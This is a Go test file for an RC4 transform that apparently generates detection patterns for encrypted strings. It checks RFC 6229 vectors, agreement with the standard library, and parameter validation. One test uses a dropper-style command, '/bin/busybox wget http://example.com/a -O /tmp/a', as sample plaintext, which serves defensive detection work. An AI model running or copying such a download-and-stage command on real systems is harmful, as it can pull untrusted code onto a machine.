package pipeline

import (
	"bytes"
	"crypto/rc4"
	"encoding/hex"
	"fmt"
	"strings"
	"testing"
)

// The RC4 keystream against the test vectors of RFC 6229, section 2: a string of zero
// bytes comes out as the keystream itself, at each offset the RFC lists.
func TestRC4AgainstRFC6229(t *testing.T) {
	zeros := make([]byte, 16)
	for _, c := range []struct {
		key    string
		offset int
		want   string
	}{
		{"0102030405", 0, "b2396305f03dc027ccc3524a0a1118a8"},
		{"0102030405", 16, "6982944f18fc82d589c403a47a0d0919"},
		{"0102030405", 240, "28cb1132c96ce286421dcaadb8b69eae"},
		{"0102030405", 256, "1cfcf62b03eddb641d77dfcf7f8d8c93"},
		{"0102030405", 4096, "ff25b58995996707e51fbdf08b34d875"},
		{"0102030405060708090a", 4096, "08b6be45124a43e2eb77953f84dc8553"},
		{"0102030405060708090a0b0c0d0e0f10", 0, "9ac7cc9a609d1ef7b2932899cde41b97"},
		{"0102030405060708090a0b0c0d0e0f10", 16, "5248c4959014126a6e8a84f11d1a9e1c"},
		{"0102030405060708090a0b0c0d0e0f10", 240, "065902e4b620f6cc36c8589f66432f2b"},
		{"0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20", 0, "eaa6bd25880bf93d3f5d1e4ca2611d91"},
		{"0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20", 256, "02e1e7056b0f623900496422943e97b6"},
		{"833222772a", 0, "80ad97bdc973df8a2e879e92a497efda"},
		{"833222772a", 16, "20f060c2f2e5126501d3d4fea10d5fc0"},
		{"833222772a", 4096, "bf42c3018c2f7c66bfde524975768115"},
	} {
		want, err := hex.DecodeString(c.want)
		if err != nil {
			t.Fatal(err)
		}
		step := fmt.Sprintf("rc4(key=hex:%s,offset=%d)", c.key, c.offset)
		if got := only(t, step, zeros); !bytes.Equal(got, want) {
			t.Errorf("%s: %x, want %x", step, got, want)
		}
	}
}

// Against the standard library's RC4, for keys of every length the cipher takes and a
// string at the start of the stream and inside it.
func TestRC4AgainstTheStandardLibrary(t *testing.T) {
	text := []byte("/bin/busybox wget http://example.com/a -O /tmp/a")
	for _, key := range []string{"k", "Key", "Secret", "sixteen byte key", strings.Repeat("0123456789abcdef", 16)} {
		c, err := rc4.NewCipher([]byte(key))
		if err != nil {
			t.Fatal(err)
		}
		buf := append(append(bytes.Repeat([]byte{'.'}, 37), text...), "after"...)
		enc := make([]byte, len(buf))
		c.XORKeyStream(enc, buf)
		// The string 37 bytes into the buffer is found with offset=37, and with a range
		// of offsets that holds 37, and not with the default offset.
		at := only(t, "rc4(key="+key+",offset=37)", text)
		if !bytes.Equal(at, enc[37:37+len(text)]) {
			t.Errorf("key of %d bytes: offset=37 is not what the library gives", len(key))
		}
		vs := values(t, "rc4(key="+key+",offset=30-40)", text)
		if len(vs) != 11 || !bytes.Equal(vs[7], at) {
			t.Errorf("key of %d bytes: offset=30-40 gives %d patterns, or the eighth is not offset 37", len(key), len(vs))
		}
		if bytes.Contains(enc, only(t, "rc4(key="+key+")", text)) {
			t.Errorf("key of %d bytes: the pattern for the start of the stream is in a buffer that holds the string 37 bytes in", len(key))
		}
		// The whole buffer from the start is what the default gives.
		if got := only(t, "rc4(key="+key+")", buf); !bytes.Equal(got, enc) {
			t.Errorf("key of %d bytes: the start of the stream is not what the library gives", len(key))
		}
	}
}

func TestRC4Parameters(t *testing.T) {
	for _, bad := range []string{"rc4", "rc4(key=)", "rc4(key=hex:zz)", "rc4(key=k,offset=-1)", "rc4(key=k,offset=65536)", "rc4(key=k,offset=9-3)",
		"rc4(key=" + strings.Repeat("a", 257) + ")"} {
		if _, err := Resolve(bad); err == nil {
			t.Errorf("%s was accepted", bad[:min(len(bad), 40)])
		}
	}
	// A key given as hex is the bytes, and a key of 256 bytes is taken.
	if a, b := only(t, "rc4(key=hex:4b6579)", []byte("Plaintext")), only(t, "rc4(Key)", []byte("Plaintext")); !bytes.Equal(a, b) || hex.EncodeToString(a) != "bbf316e8d940af0ad3" {
		t.Errorf("rc4(Key) of Plaintext = %x and %x, want bbf316e8d940af0ad3", b, a)
	}
	if _, err := Resolve("rc4(key=" + strings.Repeat("a", 256) + ")"); err != nil {
		t.Errorf("a key of 256 bytes: %v", err)
	}
	// Each pattern says where in the stream it matches.
	pl, _ := Resolve("rc4(key=Key,offset=0-1)")
	outs, _ := pl.Run([]byte("Plaintext"))
	if len(outs) != 2 || outs[0].Limit != "only at the start of the RC4 stream" || outs[1].Limit != "only at offset 1 of the RC4 stream" {
		t.Errorf("limits: %+v", outs)
	}
}
